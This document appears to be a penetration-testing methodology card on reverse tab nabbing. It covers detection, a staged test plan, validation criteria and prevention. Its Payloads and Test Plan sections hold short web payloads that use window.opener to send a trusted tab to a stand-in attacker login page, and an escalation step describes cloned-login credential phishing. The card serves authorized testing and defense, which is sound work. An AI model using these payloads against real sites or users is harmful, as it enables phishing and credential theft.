# Reverse Tab Nabbing

`pentesting-web/reverse-tab-nabbing.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/reverse-tab-nabbing.md)

> A newly-opened context that retains a window.opener reference can navigate the original tab to an attacker page (e.g. a fake login/session-expired page), harvesting credentials when the victim returns to the tab they trust.

## Fire when you see (fingerprints)
- Links/forms opening new contexts: window.open() without noopener; target to a named (non-_blank) target without rel=noopener; _blank with explicit rel=opener
- User-controlled URL in <a>/<area>/<form> with a named target like target="preview"/"report"
- Trusted outbound destination that can redirect to an attacker-controlled final URL
- Application JS wrappers around window.open
- Response lacking Cross-Origin-Opener-Policy: same-origin (or only same-origin-allow-popups)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* find a real new-context opener flow — `window.open()` without `noopener`, a named (non-`_blank`) target without `rel=noopener`, or `_blank` with explicit `rel=opener`; point at the exact `<a>`/`<form>`/JS wrapper and its destination · *expect:* ≥1 such control with a user-influenceable or redirectable destination (plain `_blank` with no `rel=opener` is implicit-noopener in modern browsers → not it) · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] controlled test account if the flow is behind auth; serve the attacker canary (`python3 -m http.server`); proxy on in the REAL in-scope browser/WebView (source inspection alone is unreliable); capture a clean baseline of the click path.

**P1 · Surface mapping**
- [P1.1] console-inventory every target with the `querySelectorAll('a[target],area[target],form[target]')` map from Detection — one row per {tag, target, rel, destination}.
- [P1.2] grep loaded JS for `window.open(` and app wrappers; list each call site and whether its feature string carries `noopener`; flag trusted outbound links that can redirect to an attacker URL.

**P2 · Detection probes**
- [P2.1] *trigger:* any opener flow from P1 (named target / `rel=opener` / `window.open` without `noopener`), or a trusted link whose redirect tail you control · *do:* point its destination (or the redirect tail) at the Canary in Payloads and click through the REAL path · *expect:* canary logs `hasOpener:true` (i.e. `{hasOpener:true, openerClosed:undefined}`) · *→* pass: P3 · fail: opener severed — name which control did it (implicit `_blank`, `noopener`/`noreferrer`, `noopener` feature, or COOP) and try the next surface.
- [P2.2] *do:* read COOP on BOTH the opener response and the opened response · *expect:* header absent or only `same-origin-allow-popups` (which intentionally retains the opener — NOT equivalent to `same-origin`) · *→* pass: supports P3 · fail: `same-origin` present → opener likely severed, re-confirm via P2.1.

**P3 · Confirmation**
- [P3.1] *do:* baseline = canary that only READS `window.opener` (no navigation); confirm = the same canary calling `window.opener.location.replace('https://attacker.example/login')` (Payloads) · *expect:* the ORIGINAL tab's URL changes to the attacker page while the opened tab is unchanged — unambiguous cross-origin navigation write · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* repoint the original tab to a benign attacker-hosted page carrying a harmless visible marker (NO credential form) · *expect:* the trusted original tab now shows attacker content · floor: demo only — stop at the benign redirect.
- [P4.2] *do:* state the credential-phishing ceiling from the P4.1 proof (a cloned login / "session expired" page would harvest on victim return) — one controlled-tab screenshot suffices · floor: never stand up a real harvester or target a real user; controlled victim tab only.

**P5 · Escalation & chaining**
- [P5.1] if the opened context also exchanges data with the opener, pivot to postMessage review (Related: postmessage-vulnerabilities/README.md) — pivot: a `message` listener on either side. If the opener was reached via a trusted in-app outbound redirect, chain open-redirect → canary so the attack fires from a fully first-party link.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: click-path HAR, the target-inventory output, canary console log (`hasOpener:true`), before/after screenshots of the ORIGINAL tab's URL changing, and raw opener+opened responses showing COOP state. Run the 8-gate. Severity = demonstrated ceiling: a credential-phishing primitive proven in a real in-scope browser is typically Low/Medium (needs user interaction + a phishing step) — not an auth bypass; do not inflate.

**P7 · Write-back**
- record confirmed / refuted (e.g. implicit-noopener severed it) / blocked-by-control (COOP `same-origin`) + evidence ref to this card's results and engagement memory; always note WHICH control stopped the chain so the next session skips dead ground.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** clean-context validator drives the REAL in-scope browser/WebView through the stored click path and observes, via the benign canary at the opened destination, BOTH (1) opener retained — `window.opener !== null` logs `hasOpener:true` — AND (2) the ORIGINAL tab navigated cross-origin: `window.opener.location.replace('https://attacker.example/<benign-marker>')` actually changes the original tab's URL to the attacker origin while the opened tab is unchanged. Source inspection alone is insufficient (popup-blocking / target-reuse); the live browser navigation is the proof. A `null` opener, or the marker page loading WITHOUT the original-tab navigation firing, is a true negative.
- **Success shapes:** `window.open(url)` / `window.open(url,"_blank")` with no `noopener` feature · a user-controlled URL in `<a>`/`<area>`/`<form>` with a NAMED target (`target="preview"`/`"report"`) and no `rel="noopener"` · `_blank` with explicit `rel="opener"` · a trusted outbound link that redirects to an attacker-final-URL (chain open-redirect→canary). Opener severed by implicit `_blank` noopener (modern browsers), explicit `noopener`/`noreferrer`, `noopener` in the `window.open` feature string, or COOP `same-origin` on either response = true negative (name WHICH control). Note: COOP `same-origin-allow-popups` is NOT equivalent to `same-origin` and does NOT sever the opener. Cross-origin WindowProxy exposes only the `location.href` setter + `replace()` (reads throw) — the navigation write is exactly the exposed primitive.
- **Benign proof (floor):** own attacker-hosted canary + a controlled victim tab; repoint the original tab to a benign visible-marker page (NO credential form, NO real harvester); one navigation, stop at the observable URL change; never target a real user.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Low/Medium — a credential-phishing primitive proven in a live in-scope browser (requires victim return + a phishing step), NOT an auth bypass; High only if a full chain (e.g. open-redirect→first-party link→opener-nav→credential capture on a controlled tab) is demonstrated end-to-end. Precondition = victim interaction (click + return to tab), recorded separately.
- **Fallback:** clean deterministic oracle (canary `hasOpener:true` + the original tab's observed cross-origin navigation), gated on the live browser render — no judge.

**Dedup:** per-input · key = the opener-retaining sink (the specific `<a>`/`<form>`/`window.open` call-site + its target/rel) × the external destination — each opener-flow is its own fix; COOP absence is a defense-in-depth note, not a separate finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inventory targets in console: [...document.querySelectorAll('a[target],area[target],form[target]')].map(e=>({tag:e.tagName,target:e.target,rel:e.rel,destination:e.href||e.action}))
- Grep loaded JS for window.open and app wrappers
- Trace the real click path; confirm opener via attacker canary page, don't assume missing rel on plain _blank is exploitable (modern browsers give _blank implicit noopener)
- Canary payload reads window.opener!==null and opener?.closed; a null opener alone does not identify which control stopped the chain — check implicit _blank protection, explicit noopener/noreferrer, noopener in window.open features, and COOP on both responses


## Exploitation
- From the opened attacker page call window.opener.location = ... or window.opener.location.replace('https://attacker/login') to repoint the original tab
- Follow full navigation chains: opener belongs to the auxiliary browsing context; a later response severs it only when policy (incompatible COOP) triggers a browsing-context-group switch
- Cross-origin WindowProxy exposes location.href setter and location.replace() (the navigation write needed) even though reads throw SecurityError


## Escalation
- Navigate original tab to a cloned login / 'session expired' page -> credential phishing against a tab the victim already trusts
- If data is also exchanged with the opened context, review postMessage attack surface


## Bypasses
- Cross-Origin-Opener-Policy: same-origin-allow-popups is NOT equivalent to same-origin — it intentionally retains opener references to some cross-origin popups, so it does not prevent the attack


## Payloads
```
<a href="http://attacker/malicious.html" target="_blank" rel="opener">...</a>
window.opener.location = "http://attacker/malicious_redir.html";
Canary: const r={hasOpener:window.opener!==null,openerClosed:window.opener?.closed}; if(r.hasOpener) window.opener.location.replace('https://attacker.example/login');
```


## Tools
- python3 -m http.server (serve vulnerable.html/malicious.html/malicious_redir.html locally)
- Browser DevTools console for querySelectorAll target inventory


## Notes
- Cross-origin WindowProxy surface: window/self/top/parent/opener refs, location (href setter + replace() only), close()/closed/focus()/blur(), frames/length/indexed child windows, postMessage(); other props throw SecurityError or return undefined
- Prevention: rel=noopener on untrusted <a>/<area>/<form> with any new-context target; pass noopener in every window.open feature string; avoid rel=opener for untrusted destinations; COOP: same-origin for defense in depth
- Test in the actual browser/WebView in scope — source inspection alone is unreliable due to popup blocking and target reuse


## Diagrams to review (not in text)
- `https://owasp.org/www-community/assets/images/TABNABBING_OVERVIEW_WITH_LINK.png` — OWASP diagram: parent-child page relationship WITH back link (window.opener reference retained) when no prevention attribute is used
  https://owasp.org/www-community/assets/images/TABNABBING_OVERVIEW_WITH_LINK.png
- `https://owasp.org/www-community/assets/images/TABNABBING_OVERVIEW_WITHOUT_LINK.png` — OWASP diagram: parent-child page relationship WITHOUT back link (opener severed) when prevention attribute is used
  https://owasp.org/www-community/assets/images/TABNABBING_OVERVIEW_WITHOUT_LINK.png


## Related
- postmessage-vulnerabilities/README.md
- special-http-headers.md (COOP/COEP)

